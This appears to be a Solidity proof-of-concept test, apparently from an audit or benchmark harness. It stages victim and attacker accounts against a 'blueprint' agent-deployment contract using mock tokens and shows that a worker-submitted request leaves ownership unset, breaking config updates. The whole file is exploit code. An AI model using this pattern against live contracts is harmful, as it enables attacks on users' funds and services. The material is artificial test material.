// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_293_L04_r2 is ExhibitHarness {
    address constant WORKER = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);
    bytes32 constant PROJECT_ID_1 = bytes32(uint256(1));
    bytes32 constant PROJECT_ID_2 = bytes32(uint256(2));
    uint256 constant VICTIM_PK = 0xA11CE;

    address victim;
    address attacker;

    function exploit() internal override {
        victim = vm.addr(VICTIM_PK);
        attacker = address(0xB0B);

        mockToken.mint(victim, 1000);
        mockToken.mint(attacker, 1000);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        _setup();

        bool okBefore = _beforeProbe();
        assertTrue(okBefore, "before probe failed");

        bytes32 req2 = _attack();

        bool okAfter = _afterProbe(req2);
        assertFalse(okAfter, "after probe should fail (ownership unset)");
    }

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 1);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);

        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), 1000);
    }

    function _beforeProbe() private returns (bool) {
        vm.prank(victim);
        bytes32 req1 = blueprint.createAgentWithToken(
            PROJECT_ID_1, "proposal1", WORKER, "url1", address(mockToken)
        );

        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("updateWorkerDeploymentConfig(address,bytes32,bytes32,string)")),
            address(mockToken),
            PROJECT_ID_1,
            req1,
            "newConfig1"
        );

        vm.startPrank(victim);
        bool ok = _probe("updateConfig", address(blueprint), data);
        vm.stopPrank();
        return ok;
    }

    function _attack() private returns (bytes32) {
        vm.prank(attacker);
        bytes32 req2 = blueprint.createProjectIDAndDeploymentRequest(
            PROJECT_ID_2, "proposal2", "url2"
        );

        vm.prank(WORKER);
        blueprint.submitDeploymentRequest(PROJECT_ID_2, req2);

        return req2;
    }

    function _afterProbe(bytes32 req2) private returns (bool) {
        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("updateWorkerDeploymentConfig(address,bytes32,bytes32,string)")),
            address(mockToken),
            PROJECT_ID_2,
            req2,
            "newConfig2"
        );

        vm.startPrank(attacker);
        bool ok = _probe("updateConfig", address(blueprint), data);
        vm.stopPrank();
        return ok;
    }
}
